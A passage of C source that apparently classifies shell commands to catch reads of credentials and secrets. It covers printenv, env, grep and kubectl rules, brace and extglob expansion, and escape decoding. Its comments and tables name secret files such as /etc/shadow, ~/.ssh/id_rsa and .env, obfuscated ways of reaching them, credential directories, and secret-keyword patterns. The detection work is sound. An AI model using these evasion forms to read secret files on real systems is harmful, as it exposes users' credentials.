        if (data && cmd_exempt) continue;            /* echo "//evil/x" prints a string */
        if (!sens_word_unc(t, n) && n > 0 && t[0] == '-') {
            const char *eq = memchr(t, '=', n);
            if (eq) (void)sens_word_unc(eq + 1, n - (size_t)(eq + 1 - t));
        }
    }
    return cmd_exempt;
}

/* 1 when the lower- or upper-case text `lit` (lower case) is in s[0..n). */
static int sens_has_ci(const char *s, size_t n, const char *lit)
{
    size_t ll = strlen(lit);
    for (size_t i = 0; i + ll <= n; i++)
        if (ci_memcmp(s + i, lit, ll) == 0) return 1;
    return 0;
}

static void sens_scan_unc(const char *seg, size_t n)
{
    char stack_buf[1024];
    char *buf = stack_buf;
    if (2 * n + 4 > sizeof stack_buf) {
        buf = (char *)malloc(2 * n + 4);
        if (!buf) { sens_note_net(NULL, 0); return; }
    }
    size_t m = sens_decode_words(seg, n, buf, 0);
    int ex0 = sens_scan_unc_reading(buf, m, 0, -1), ex1 = ex0;
    if (memchr(seg, '\\', n)) {
        m = sens_decode_words(seg, n, buf, 1);
        ex1 = sens_scan_unc_reading(buf, m, 1, -1);
    }
    /* A segment can hold more than one command: a newline does not split
     * one, and a device ruleset does not split at '|' or a lone '&'
     * ("grep x F || cat -ne //h/s/f" is one segment there). The reading
     * above runs the first command's option reading over them all, taking
     * cat's "-ne" for grep's "-e". So each part between a newline, '|',
     * '&', ';', a parenthesis or a backtick outside quotes is read again on
     * its own as well, with the whole line's echo exemption. A reading
     * only adds marks, so the line keeps every one either finds. */
    size_t a = 0;
    char q = 0;
    int split = 0;
    for (size_t i = 0; i <= n; i++) {
        if (i < n) {
            char c = seg[i];
            if (q) {
                if (c == q) q = 0;
                else if (c == '\\' && q == '"' && i + 1 < n) i++;
                continue;
            }
            if (c == '\'' || c == '"') { q = c; continue; }
            if (c == '\\' && i + 1 < n) { i++; continue; }
            if (!c || !strchr("\n|&;()`", c)) continue;
            split = 1;
        }
        if (i > a && split) {
            m = sens_decode_words(seg + a, i - a, buf, 0);
            (void)sens_scan_unc_reading(buf, m, 0, ex0);
            if (memchr(seg + a, '\\', i - a)) {
                m = sens_decode_words(seg + a, i - a, buf, 1);
                (void)sens_scan_unc_reading(buf, m, 1, ex1);
            }
        }
        a = i + 1;
    }
    if (buf != stack_buf) free(buf);
}

/* The phrase one word names as a path: "--file=~/.netrc", "host:~/.ssh/id_rsa",
 * "if=.env", "@.env": the path is the part after an '=', a ':' or curl's '@'. */
static const char *sens_word_path_phrase(const char *w, size_t n)
{
    size_t a = 0;
    for (size_t k = 0; k <= n; k++) {
        if (k == n || w[k] == '=' || w[k] == ':') {
            const char *ph = sens_path_phrase(w + a, k - a);
            if (ph) return ph;
            a = k + 1;
            if (a < n && w[a] == '@') a++;
        }
    }
    /* A bracket class holds '=' and ':' as members ("shado[w:]",
     * "[=s]hadow", "[[:alpha:]]"): the word is also read whole. */
    if (n > 0 && memchr(w, '[', n) && (memchr(w, '=', n) || memchr(w, ':', n)))
        return sens_path_phrase(w, n);
    return NULL;
}

/* The phrase one word names as a path, read as written, with its escapes and
 * variables taken out ("/etc/sha^dow", ".e%X%nv", "/etc/sha${X}dow"), and
 * through each alternative of a brace list or sequence ("/etc/{shadow,x}",
 * ".en{v..v}"). A brace word too large to list (see SENS_ALT_LEN; a numeric
 * sequence of more than SENS_ALT_MAX values inside a word too) marks the
 * line, as does allocation failure: fail closed. */
static const char *sens_opaque_path_phrase(const char *w, size_t n)
{
    const char *ph = sens_word_path_phrase(w, n);
    if (ph) return ph;
    int esc = memchr(w, '^', n) || memchr(w, '%', n) || memchr(w, '$', n) || memchr(w, '`', n);
    if (esc) {
        char *u = (char *)malloc(n + 1);
        if (!u) return SENS_CRED;
        size_t m = sens_word_unescaped(w, n, u, n + 1);
        if (m != n) ph = sens_word_path_phrase(u, m);
        free(u);
        if (ph) return ph;
    }
    if (sens_has_brace_list(w, n)) {
        if (n >= SENS_ALT_LEN) return SENS_COMPLEX;
        char (*alts)[SENS_ALT_LEN] = (char (*)[SENS_ALT_LEN])malloc((size_t)SENS_ALT_MAX * SENS_ALT_LEN);
        int cnt = 0;
        if (!alts) return SENS_CRED;
        if (!sens_brace_expand(w, n, alts, SENS_ALT_MAX, &cnt, 0)) {
            ph = SENS_COMPLEX;
        } else {
            char u[SENS_ALT_LEN];
            for (int i = 0; i < cnt && !ph; i++) {
                size_t al = strlen(alts[i]);
                ph = sens_word_path_phrase(alts[i], al);
                if (!ph && esc) {
                    size_t m = sens_word_unescaped(alts[i], al, u, sizeof u);
                    if (m != al) ph = sens_word_path_phrase(u, m);
                }
            }
        }
        free(alts);
    }
    return ph;
}

/* The first sensitive phrase in one normalised reading, word by word. */
static const char *sens_scan_reading(const char *s, size_t n)
{
    size_t i = 0;
    while (i < n) {
        while (i < n && sens_is_word_break(s[i])) i++;
        size_t st = i;
        while (i < n && !sens_is_word_break(s[i])) i++;
        if (i == st) continue;
        if (sens_spend(i - st + 1)) return SENS_COMPLEX;
        if (sens_var_in_word(s + st, i - st)) return SENS_VAR;
        const char *ph = sens_opaque_path_phrase(s + st, i - st);
        if (ph) return ph;
    }
    return NULL;
}

/* ----- Extglob: "@(a|b)", "?(a)", "*(a)", "+(a)", "!(a)" -----
 * bash (extglob, on in interactive shells and in [[ ]]) matches a name
 * against each alternative. The extra reading turns a group into a brace
 * list the path rules already expand: "@(a|b)" (and "?", "*", "+") into
 * "{,a,b}" (one repetition, or none: more readings, never fewer), and
 * "!(a)" into '*'. Rewritten in place: it never writes ahead of what it has
 * read. Nested deeper than SENS_EXTGLOB_DEPTH, or holding a negation inside
 * a negation ("!(!(a))" is "a"), it returns (size_t)-1 and the caller marks
 * the line. */
#define SENS_EXTGLOB_DEPTH 32

static int sens_has_extglob(const char *s, size_t n)
{
    for (size_t i = 0; i + 1 < n; i++)
        if (s[i + 1] == '(' && s[i] && strchr("?*+@!", s[i])) return 1;
    return 0;
}

static size_t sens_extglob_reading(char *s, size_t n)
{
    unsigned char kind[SENS_EXTGLOB_DEPTH];   /* 0 a group, 1 "!(", 2 a plain '(' */
    int depth = 0, neg = 0;
    size_t o = 0;
    for (size_t i = 0; i < n; i++) {
        char c = s[i];
        if (c && strchr("?*+@!", c) && i + 1 < n && s[i + 1] == '(') {
            if (depth == SENS_EXTGLOB_DEPTH) return (size_t)-1;
            /* "!(!(shadow))" is "shadow": a negation inside a negation is
             * not read, the line is marked */
            if (c == '!' && neg) return (size_t)-1;
            kind[depth++] = c == '!' ? 1 : 0;
            if (!neg) {
                if (c == '!') s[o++] = '*';
                else { s[o++] = '{'; s[o++] = ','; }
            }
            if (c == '!') neg++;
            i++;
            continue;
        }
        if (depth > 0 && c == '(') {
            if (depth == SENS_EXTGLOB_DEPTH) return (size_t)-1;
            kind[depth++] = 2;
            if (!neg) s[o++] = c;
            continue;
        }
        if (depth > 0 && c == ')') {
            unsigned char k = kind[--depth];
            if (k == 1) neg--;
            else if (!neg) s[o++] = k == 0 ? '}' : ')';
            continue;
        }
        if (neg) continue;
        s[o++] = depth > 0 && c == '|' ? ',' : c;
    }
    s[o] = '\0';
    return o;
}

/* The extglob reading of a whole command line, once per top-level call: an
 * alternative list ("@(passwd|shadow)") holds a '|', which splits segments.
 * Read as written and, when the line holds ANSI-C or locale quoting, also
 * decoded as sens_scan_text() decodes it ("@($'shadow')", "@(sha$'\x64'ow)"),
 * each decoded reading cut at a NUL too when it held one. */
static __attribute__((noinline)) void sens_scan_extglob(const char *s, size_t n)
{
    if (sens_phrase[0] || !sens_has_extglob(s, n)) return;
    char *buf = (char *)malloc(n + 1);
    if (!buf) { sens_note(SENS_CRED); return; }
    int has_ansi = 0;
    for (const char *d = memchr(s, '$', n); d && !has_ansi;
         d = memchr(d + 1, '$', n - (size_t)(d + 1 - s)))
        has_ansi = d + 1 < s + n && (d[1] == '\'' || d[1] == '"');
    static const int modes[5] = {
        0, SENS_ANSI, SENS_ANSI | SENS_ANSI_NUL_CUT, SENS_ANSI | SENS_ANSI_IN_DQ,
        SENS_ANSI | SENS_ANSI_IN_DQ | SENS_ANSI_NUL_CUT
    };
    const char *ph = NULL;
    for (int k = 0; k < 5 && !ph && !sens_phrase[0]; k++) {
        if (k > 0 && !has_ansi) break;
        if ((modes[k] & SENS_ANSI_NUL_CUT) && !sens_ansi_nul) continue;
        if (!(modes[k] & SENS_ANSI_NUL_CUT)) sens_ansi_nul = 0;
        size_t m = sens_normalise(s, n, buf, 0, 0, modes[k]);
        m = sens_extglob_reading(buf, m);
        ph = m == (size_t)-1 ? SENS_COMPLEX : sens_scan_reading(buf, m);
    }
    if (ph) sens_note(ph);
    free(buf);
}

/* 1 when the segment seg[0..n) runs a command that only names a path and
 * never shows a file's content (echo, ls, stat, test, cd, ...), with no
 * substitution, input redirection or pipe that could hand the name to
 * another command. The text after the segment is read up to the next
 * non-blank character: a pipe there ("echo $KUBECONFIG | xargs cat") also
 * rules it out. */
/* Set for the whole top-level line (classify_core() at depth 0) when the
 * line can hand a path one segment names on to another command: then no
 * segment counts as only naming a path. */
static _Thread_local int sens_line_hands_on = 0;

/* 1 when the line s[0..n) can hand a path on: "$_" or "${_" (the last word
 * of the command before); history expansion, a '!' outside single quotes
 * followed by a word designator or event ("!$", "!!:1", "!-1", "!echo:1";
 * not "!=", "! cmd", "$!", "${!x}" or a glob's "[!a]"); a pipe anywhere
 * ("|", "|&", not "||"); any '(' (a subshell, a substitution, PowerShell's
 * "(gc $env:X)"); a "{ ...; }" group; bash 5.3's "${ ...; }" and
 * "${| ...; }". Quotes are not looked at for these last ones: more marks,
 * never fewer. */
static int sens_line_can_hand_on(const char *s, size_t n)
{
    int sq = 0, dq = 0;
    for (size_t i = 0; i < n; i++) {
        char c = s[i];
        if (c == '$' && i + 1 < n &&
            (s[i + 1] == '_' || (s[i + 1] == '{' && i + 2 < n && s[i + 2] == '_')))
            return 1;
        if (c == '(') return 1;
        if (c == '|') {
            if (i + 1 < n && s[i + 1] == '|') { i++; continue; }   /* "||" */
            return 1;
        }
        if (c == '{' && i + 1 < n &&
            (s[i + 1] == ' ' || s[i + 1] == '\t' || s[i + 1] == '\n' ||
             (i > 0 && s[i - 1] == '$' && s[i + 1] == '|')))
            return 1;                    /* "{ cmd; }", "${ cmd; }", "${| cmd; }" */
        if (sq) { if (c == '\'') sq = 0; continue; }
        if (c == '\\') { i++; continue; }
        if (c == '"') { dq = !dq; continue; }
        if (c == '\'' && !dq) { sq = 1; continue; }
        if (c != '!' || i + 1 >= n) continue;
        if (i > 0 && (s[i - 1] == '$' || s[i - 1] == '{' || s[i - 1] == '[')) continue;
        char d = s[i + 1];
        if (isalnum((unsigned char)d) || (d && strchr("$*:!-^?#%_", d))) return 1;
    }
    return 0;
}

static int sens_seg_names_paths_only(const char *seg, size_t n)
{
    static const char *const cmds[] = {
        "echo", "printf", "ls", "dir", "stat", "test", "[", "[[", "printenv", "cd", "pushd",
        "realpath", "readlink", "dirname", "basename", "write-host",
        "write-output", "test-path", "set-location", "sl", "get-childitem", "gci", NULL
    };
    size_t i = 0;
    if (sens_line_hands_on) return 0;
    for (size_t k = 0; k + 1 < n; k++)
        if ((seg[k] == '$' && seg[k + 1] == '(') || ((seg[k] == '<' || seg[k] == '>') && seg[k + 1] == '('))
            return 0;
    if (memchr(seg, '`', n) || memchr(seg, '<', n)) return 0;
    const char *after = seg + n;
    while (*after == ' ' || *after == '\t') after++;
    if (*after == '|' && after[1] != '|') return 0;
    while (i < n && (seg[i] == ' ' || seg[i] == '\t')) i++;
    size_t st = i;
    while (i < n && !sens_is_word_break(seg[i])) i++;
    if (i == st || memchr(seg + st, '=', i - st) || memchr(seg + st, '"', i - st) ||
        memchr(seg + st, '\'', i - st) || memchr(seg + st, '\\', i - st) ||
        memchr(seg + st, '$', i - st))
        return 0;
    size_t bl;
    const char *b = strip_path(seg + st, i - st, &bl);
    for (int k = 0; cmds[k]; k++)
        if (sens_ci_eq(b, bl, cmds[k])) return 1;
    return 0;
}

/* Scans one segment's text for sensitive paths and variables. Leaf function:
 * it never recurses, so its buffer does not count against the classifier's
 * recursion depth. Allocation failure fails closed. */
static __attribute__((noinline)) void sens_scan_text(const char *seg, size_t n)
{
    sens_scan_unc(seg, n);
    /* Inside a command substitution the text is a piece of a segment whose
     * readings were scanned already (word for word the same words): read
     * once, not once per nesting level. */
    if (sens_in_subst || sens_phrase[0]) return;
    char stack_buf[512];
    char *buf = stack_buf;
    if (n + 1 > sizeof stack_buf) {
        buf = (char *)malloc(n + 1);
        if (!buf) { sens_note(SENS_CRED); return; }
    }
    sens_path_names_only = sens_seg_names_paths_only(seg, n);
    int has_bs = memchr(seg, '\\', n) != NULL;
    int has_bt = memchr(seg, '`', n) != NULL;
    int has_ansi = 0;
    for (const char *d = memchr(seg, '$', n); d && !has_ansi;
         d = memchr(d + 1, '$', n - (size_t)(d + 1 - seg)))
        has_ansi = d + 1 < seg + n && (d[1] == '\'' || d[1] == '"');
    const char *ph = NULL;
    size_t m = sens_normalise(seg, n, buf, 0, 0, 0);
    ph = sens_scan_reading(buf, m);
    /* The decoded readings: where $'...' really opens, then also inside
     * double quotes ("${x:-$'...'}"); each also cut at a NUL when it held
     * one, since a NUL ends an ANSI-C string. */
    static const int ansi_modes[2] = { SENS_ANSI, SENS_ANSI | SENS_ANSI_IN_DQ };
    for (int k = 0; k < 2 && !ph && has_ansi; k++) {
        sens_ansi_nul = 0;
        m = sens_normalise(seg, n, buf, 0, 0, ansi_modes[k]);
        ph = sens_scan_reading(buf, m);
        if (!ph && sens_ansi_nul) {
            m = sens_normalise(seg, n, buf, 0, 0, ansi_modes[k] | SENS_ANSI_NUL_CUT);
            ph = sens_scan_reading(buf, m);
        }
    }
    if (!ph && has_bs) {
        m = sens_normalise(seg, n, buf, 1, 0, 0);
        ph = sens_scan_reading(buf, m);
    }
    if (!ph && has_bt) {
        m = sens_normalise(seg, n, buf, 0, 1, 0);
        ph = sens_scan_reading(buf, m);
    }
    sens_path_names_only = 0;
    if (ph) sens_note(ph);
    if (buf != stack_buf) free(buf);
}

/* ----- Command rules ----- */

#define SENS_ARGS_MAX 256
#define SENS_ARG_LEN 160
#define SENS_MANY CMD_PHRASE_TOO_MANY

typedef struct {
    char (*a)[SENS_ARG_LEN];   /* heap, SENS_ARGS_MAX entries */
    int n;        /* stored: every argument, up to SENS_ARGS_MAX */
    int total;    /* seen */
    int over;     /* more than SENS_ARGS_MAX arguments, or no memory: the
                   * rules cannot see them all and fail closed */
} SensArgs;

/* Reads the arguments of the segment at p, all of them up to SENS_ARGS_MAX
 * (next_token() measures the rest of the text on every call, so an unbounded
 * loop would be quadratic on a very long line). Nothing is dropped silently:
 * past the limit, or when the memory is missing, `over` is set and the
 * caller marks the command. */
static void sens_args_read(SensArgs *g, const char *p)
{
    const char *ts;
    size_t tl;
    g->n = g->total = g->over = 0;
    g->a = (char (*)[SENS_ARG_LEN])malloc((size_t)SENS_ARGS_MAX * SENS_ARG_LEN);
    if (!g->a) { g->over = 1; return; }
    while (next_token(&p, &ts, &tl)) {
        if (g->n >= SENS_ARGS_MAX) { g->over = 1; g->total++; break; }
        g->total++;
        if (sens_plain(ts, tl, g->a[g->n], SENS_ARG_LEN)) g->over = 1;
        if (sens_has_brace_list(g->a[g->n], strlen(g->a[g->n]))) {
            /* "{-H,host}" is two words to the shell: store each one. */
            char (*alts)[SENS_ALT_LEN] = (char (*)[SENS_ALT_LEN])malloc((size_t)SENS_ALT_MAX * SENS_ALT_LEN);
            int cnt = 0;
            if (!alts || !sens_brace_expand(g->a[g->n], strlen(g->a[g->n]), alts, SENS_ALT_MAX,
                                            &cnt, 0) ||
                g->n + cnt > SENS_ARGS_MAX) {
                g->over = 1;
            } else {
                for (int k = 0; k < cnt; k++) {
                    snprintf(g->a[g->n], SENS_ARG_LEN, "%s", alts[k]);
                    if (strlen(alts[k]) >= SENS_ARG_LEN) g->over = 1;
                    g->n++;
                }
                g->n--;
            }
            free(alts);
        }
        g->n++;
    }
}

static void sens_args_free(SensArgs *g)
{
    free(g->a);
    g->a = NULL;
    g->n = 0;
}

/* Rewrites every argument as sens_word_unescaped() reads it (cmd's ^ and
 * %VAR%, and the shell's variables, taken out). 1 when any changed: the
 * rules then run again on this reading ("sec^rets", "--ser%X%ver=h"). */
static int sens_args_unescape(SensArgs *g)
{
    int changed = 0;
    for (int i = 0; i < g->n; i++) {
        char u[SENS_ARG_LEN];
        size_t l = strlen(g->a[i]);
        if (!strpbrk(g->a[i], "^%$`\"")) continue;
        size_t m = sens_word_unescaped(g->a[i], l, u, sizeof u);
        if (m == l && memcmp(u, g->a[i], l) == 0) continue;
        memcpy(g->a[i], u, m + 1);
        changed = 1;
    }
    return changed;
}

static int sens_streqi(const char *a, const char *b)
{
    size_t la = strlen(a);
    return la == strlen(b) && ci_memcmp(a, b, la) == 0;
}

static int sens_arg_is_flag(const char *s) { return s[0] == '-' && s[1] != '\0'; }

/* Index of the nth (0-based) argument that is not a flag, or -1. */
static int sens_nonflag(const SensArgs *g, int nth)
{
    for (int i = 0; i < g->n; i++)
        if (!sens_arg_is_flag(g->a[i]) && nth-- == 0) return i;
    return -1;
}

static int sens_arg_eq(const SensArgs *g, int i, const char *lit)
{
    return i >= 0 && i < g->n && sens_streqi(g->a[i], lit);
}

static int sens_any_arg(const SensArgs *g, const char *lit)
{
    for (int i = 0; i < g->n; i++)
        if (sens_streqi(g->a[i], lit)) return 1;
    return 0;
}

/* 1 when a single-dash flag cluster among the arguments contains `letter`. */
static int sens_short_flag_has(const SensArgs *g, char letter)
{
    for (int i = 0; i < g->n; i++)
        if (g->a[i][0] == '-' && g->a[i][1] != '-' && strchr(g->a[i] + 1, letter)) return 1;
    return 0;
}

/* Past the words a command line puts in front of a command: assignments,
 * "exec", "{", "(" and the shell's own keywords, busybox or toybox, which run
 * the command that follows, and the wrappers that take arguments of their own
 * ("chrt -f 1 cmd", "taskset -c 0 cmd", "flock /tmp/l cmd"). */
static void sens_peel(const char **base, size_t *bl, const char **args)
{
    static const char *const kw[] = {
        "{", "}", "!", "exec", "builtin", "command", "busybox", "toybox", "then", "else", "elif",
        "do", "if", "while", "until", "strace", "ltrace", NULL
    };
    int after_cmd = 0;
    for (int guard = 0; guard < 12; guard++) {
        while (*bl > 0 && (**base == '(' || **base == '{')) { (*base)++; (*bl)--; }
        /* An assignment is judged on the raw word: its value may hold a '/'
         * that strip_path() would take for a directory. */
        int isassign = 0;
        if (*bl > 0 && (isalpha((unsigned char)**base) || **base == '_')) {
            size_t k = 0;
            while (k < *bl && (isalnum((unsigned char)(*base)[k]) || (*base)[k] == '_')) k++;
            isassign = k < *bl && (*base)[k] == '=';
        }
        if (!isassign && *bl > 0) *base = strip_path(*base, *bl, bl);
        int skip = *bl == 0 || tok_in_list(*base, *bl, kw) || (after_cmd && **base == '-') || isassign;
        int was_cmd = tok_eq(*base, *bl, "command") || tok_eq(*base, *bl, "exec") ||
                      (after_cmd && **base == '-');
        int chrt = tok_eq(*base, *bl, "chrt"), taskset = tok_eq(*base, *bl, "taskset"),
            flock = tok_eq(*base, *bl, "flock");
        const char *ts;
        size_t tl;
        if (chrt || taskset || flock) {
            int listed = 0;
            for (;;) {
                if (!next_token(args, &ts, &tl)) { *bl = 0; return; }
                if (tl > 1 && ts[0] == '-') {
                    int val = (taskset && (tok_eq(ts, tl, "-c") || tok_eq(ts, tl, "--cpu-list"))) ||
                              (flock && (tok_eq(ts, tl, "-w") || tok_eq(ts, tl, "-E") ||
                                         tok_eq(ts, tl, "--timeout") ||
                                         tok_eq(ts, tl, "--conflict-exit-code")));
                    if (val) {
                        if (taskset) listed = 1;
                        if (!next_token(args, &ts, &tl)) { *bl = 0; return; }
                    }
                    continue;
                }
                break;
            }
            /* ts is the priority, mask or lock file, unless "-c" gave the list */
            if (!listed && !next_token(args, &ts, &tl)) { *bl = 0; return; }
            *base = ts;
            *bl = tl;
            after_cmd = 0;
            continue;
        }
        if (!skip) return;
        if (!next_token(args, &ts, &tl)) { *bl = 0; return; }
        /* "command -v NAME" reports where NAME is; it runs nothing */
        if (was_cmd && ts[0] == '-' && (memchr(ts, 'v', tl) || memchr(ts, 'V', tl))) { *bl = 0; return; }
        *base = ts;
        *bl = tl;
        after_cmd = was_cmd;
    }
}

/* 1 when the lower-case needle is in s (ASCII case-insensitive). */
static int sens_has_needle(const char *s, const char *needle)
{
    return sens_has_ci(s, strlen(s), needle);
}

/* 1 when a search pattern looks for a secret: a needle, "passw", "passphrase"
 * or "pass" ending a word, or "token" that is not the start of "tokenize" and
 * its kin. */
static int sens_pattern_hits(const char *pat)
{
    static const char *const needles[] = {
        "secret", "api_key", "apikey", "api-key", "private key", "private_key", "access_key",
        "credential", NULL
    };
    size_t pl = strlen(pat);
    for (int i = 0; needles[i]; i++)
        if (sens_has_needle(pat, needles[i])) return 1;
    for (size_t j = 0; j + 4 <= pl; j++) {
        if (ci_memcmp(pat + j, "pass", 4) != 0) continue;
        const char *r = pat + j + 4;
        if (ci_memcmp(r, "w", 1) == 0 && pl >= j + 5) return 1;
        if (pl >= j + 10 && ci_memcmp(r, "phrase", 6) == 0) return 1;
        if (*r == '\0' || !isalnum((unsigned char)*r)) return 1;
    }
    for (size_t j = 0; j + 5 <= pl; j++)
        if (ci_memcmp(pat + j, "token", 5) == 0 &&
            !(j + 7 <= pl && ci_memcmp(pat + j + 5, "iz", 2) == 0))
            return 1;
    return 0;
}

/* 1 when a path is a directory that holds credentials, or (recursive) lies in
 * one: "grep x /etc/ssh/sshd_config" reads one file and is not a search of
 * the directory, "grep -r x /etc/ssh" is. */
static int sens_dir_sensitive(const char *path, int recursive)
{
    static const char *const dirs[] = { ".aws", ".kube", ".gnupg", ".docker", ".azure", ".ssh", NULL };
    const char *p = path;
    const char *prev = NULL;
    size_t prev_len = 0;
    int first = 1;
    for (;;) {
        while (*p == '/') p++;
        if (!*p) break;
        const char *s = p;
        while (*p && *p != '/') p++;
        size_t l = (size_t)(p - s);
        const char *rest = p;
        while (*rest == '/') rest++;
        int is_end = !*rest;
        int hit = 0;
        for (int i = 0; dirs[i]; i++)
            if (sens_ci_eq(s, l, dirs[i])) hit = 1;
        if (prev && sens_ci_eq(prev, prev_len, ".config") &&
            (sens_ci_eq(s, l, "gcloud") || sens_ci_eq(s, l, "gh") || sens_ci_eq(s, l, "rclone")))
            hit = 1;
        if (prev && sens_ci_eq(prev, prev_len, "etc") && sens_ci_eq(s, l, "ssh")) hit = 1;
        if (first && path[0] == '/' && sens_ci_eq(s, l, "root")) hit = 1;
        if (hit && (recursive || is_end)) return 1;
        first = 0;
        prev = s;
        prev_len = l;
    }
    return 0;
}

/* grep, egrep, fgrep, rg, ag and ack: a search for a secret, or through a
 * directory that holds them. Flags that take a value ("-C 3", "-m 5",
 * "-t py", "-g '*.env'") are skipped, so the pattern is the first argument
 * that is not a flag or a flag's value, every -e / --regexp is a pattern, and
 * with -f the patterns are in a file this rule cannot see. */
static void sens_grep_rule(const SensArgs *g, int rg, int always_rec)
{
    static const char *const long_vals[] = {
        "--regexp", "--file", "--max-count", "--context", "--after-context", "--before-context",
        "--include", "--exclude", "--exclude-dir", "--exclude-from", "--directories", "--devices",
        "--label", "--binary-files", "--type", "--type-not", "--glob", "--iglob", "--threads",
        "--replace", "--max-depth", "--max-filesize", "--encoding", "--max-columns", "--pre",
        "--type-add", NULL
    };
    const char *short_vals = rg ? "ABCmtTgjerdEMf" : "ABCmdDfe";
    const char *pats[SENS_ARGS_MAX];
    const char *pos[SENS_ARGS_MAX];
    int np = 0, nq = 0, have_f = 0, after_dd = 0;
    int recursive = sens_any_arg(g, "--recursive") || sens_any_arg(g, "--dereference-recursive") ||
                    sens_any_arg(g, "--directories=recurse") ||
                    sens_short_flag_has(g, 'r') || sens_short_flag_has(g, 'R');
    for (int i = 0; i + 1 < g->n; i++)
        if ((strcmp(g->a[i], "-d") == 0 || strcmp(g->a[i], "--directories") == 0) &&
            strcmp(g->a[i + 1], "recurse") == 0)
            recursive = 1;
    if (always_rec) recursive = 1;
    for (int i = 0; i < g->n; i++) {
        const char *a = g->a[i];
        if (!after_dd && strcmp(a, "--") == 0) { after_dd = 1; continue; }
        if (!after_dd && a[0] == '-' && a[1]) {
            if (a[1] == '-') {
                const char *eq = strchr(a, '=');
                size_t nl = eq ? (size_t)(eq - a) : strlen(a);
                int is_re = nl == 8 && strncmp(a, "--regexp", 8) == 0;
                int is_file = nl == 6 && strncmp(a, "--file", 6) == 0;
                const char *v = eq ? eq + 1 : NULL;
                int takes = 0;
                for (int k = 0; long_vals[k]; k++)
                    if (strlen(long_vals[k]) == nl && strncmp(a, long_vals[k], nl) == 0) takes = 1;
                if (takes && !v && i + 1 < g->n) v = g->a[++i];
                if (is_re && v && np < SENS_ARGS_MAX) pats[np++] = v;
                if (is_file) have_f = 1;
                continue;
            }
            for (int j = 1; a[j]; j++) {
                if (!strchr(short_vals, a[j])) continue;
                const char *v = a + j + 1;
                if (!*v) v = i + 1 < g->n ? g->a[++i] : "";
                if (a[j] == 'e' && np < SENS_ARGS_MAX) pats[np++] = v;
                if (a[j] == 'f') have_f = 1;
                break;
            }
            continue;
        }
        if (nq < SENS_ARGS_MAX) pos[nq++] = a;
    }
    int first_file = 0;
    if (np == 0 && !have_f && nq > 0) { pats[np++] = pos[0]; first_file = 1; }
    for (int i = 0; i < np; i++)
        if (sens_pattern_hits(pats[i])) { sens_note(SENS_CRED); return; }
    for (int i = first_file; i < nq; i++)
        if (sens_dir_sensitive(pos[i], recursive)) { sens_note(SENS_CRED); return; }
}

/* The rules for a command word and its arguments; base is the word with its
 * path stripped. Called only where a command is about to be classified (not
 * for device rulesets), before any class rule, and returns nothing: it notes
 * the phrase. Out of line so the recursing caller carries none of its
 * buffers. */
static int sens_cmd_known(const char *base, size_t bl)
{
    static const char *const words[] = {
        "printenv", "env", "set", "export", "declare", "typeset", "compgen", "history",
        "get-history", "crontab", "kubectl", "oc", "vault", "aws", "gpg", "gpg2", "docker",
        "podman", "git", "get-childitem", "gci", "get-item", "gi", "ls", "dir", "grep", "egrep",
        "fgrep", "rg", "ag", "ack", "ps", NULL
    };
    for (int i = 0; words[i]; i++)
        if (sens_ci_eq(base, bl, words[i])) return 1;
    return 0;
}

static void sens_command_rules_known(const char *base, size_t bl, SensArgs *gp)
{
    SensArgs g = *gp;
    if (g.over) { sens_note(SENS_MANY); return; }

    if (sens_ci_eq(base, bl, "printenv")) {
        int any = 0;
        for (int i = 0; i < g.n; i++) {
            if (sens_arg_is_flag(g.a[i])) continue;
            any = 1;
            /* a variable holding a secret file's path ("printenv
             * KUBECONFIG") only names it, unless the line can hand the
             * name on to a reader: a substitution, a pipe, a group */
            size_t al = strlen(g.a[i]);
            if (sens_name_is_secret(g.a[i], al) ||
                (sens_name_is_secret_path(g.a[i], al) && (sens_line_hands_on || sens_in_subst)))
            { sens_note(SENS_VAR); return; }
            /* "printenv $Q": a name the rules cannot read, or none at all
             * (an empty expansion lists the whole environment) */
            if (strpbrk(g.a[i], "$`")) { sens_note(SENS_ENV); return; }
        }
        if (!any) sens_note(SENS_ENV);
    } else if (sens_ci_eq(base, bl, "env")) {
        for (int i = 0; i < g.n; i++) {
            const char *w = g.a[i];
            if (strcmp(w, "-u") == 0 || strcmp(w, "-C") == 0 || strcmp(w, "-S") == 0 ||
                strcmp(w, "--unset") == 0 || strcmp(w, "--chdir") == 0) { i++; continue; }
            if (sens_arg_is_flag(w) || strchr(w, '=')) continue;
            return;                       /* env runs a command */
        }
        sens_note(SENS_ENV);
    } else if (sens_ci_eq(base, bl, "set")) {
        if (g.total == 0) sens_note(SENS_ENV);
    } else if (sens_ci_eq(base, bl, "export")) {
        int only_p = 1;
        for (int i = 0; i < g.n; i++)
            if (!(sens_arg_is_flag(g.a[i]) && strchr(g.a[i], 'p'))) only_p = 0;
        if (only_p) sens_note(SENS_ENV);
    } else if (sens_ci_eq(base, bl, "declare") || sens_ci_eq(base, bl, "typeset")) {
        int names = 0;
        for (int i = 0; i < g.n; i++) {
            if (sens_arg_is_flag(g.a[i])) continue;
            names = 1;
            if (sens_short_flag_has(&g, 'p') &&
                sens_name_is_secret(g.a[i], strcspn(g.a[i], "=")))
            { sens_note(SENS_VAR); return; }
        }
        if (!names) sens_note(SENS_ENV);
    } else if (sens_ci_eq(base, bl, "compgen")) {
        if (sens_short_flag_has(&g, 'v') || sens_short_flag_has(&g, 'e')) sens_note(SENS_ENV);
        else for (int i = 0; i + 1 < g.n; i++)
            if (strcmp(g.a[i], "-A") == 0 &&
                (sens_streqi(g.a[i + 1], "variable") || sens_streqi(g.a[i + 1], "export")))
                sens_note(SENS_ENV);
    } else if (sens_ci_eq(base, bl, "history") || sens_ci_eq(base, bl, "get-history")) {
        sens_note(SENS_HIST);
    } else if (sens_ci_eq(base, bl, "crontab")) {
        if (sens_short_flag_has(&g, 'l') || sens_any_arg(&g, "--list")) sens_note(SENS_CRON);
    } else if (sens_ci_eq(base, bl, "kubectl") || sens_ci_eq(base, bl, "oc")) {
        /* The flags whose value is the next word: that word is never the
         * resource. A flag not listed is read as taking none, so the word
         * after it may be taken for the resource: more marks, never fewer
         * for a plain "secret". */
        static const char *const kube_vals[] = {
            "-n", "--namespace", "-l", "--selector", "-o", "--output", "--field-selector",
            "-L", "--label-columns", "--sort-by", "--template", "--context", "--cluster",
            "--user", "--kubeconfig", "-s", "--server", "--token", "--as", "--as-group",
            "--as-uid", "--request-timeout", "--chunk-size", "-f", "--filename", "-k",
            "--kustomize", "--subresource", "--cache-dir", "--certificate-authority",
            "--client-certificate", "--client-key", "--tls-server-name", "--profile",
            "--profile-output", "-c", "--container", "-v", "--v", "--log-dir", "--log-file",
            "--password", "--username", NULL
        };
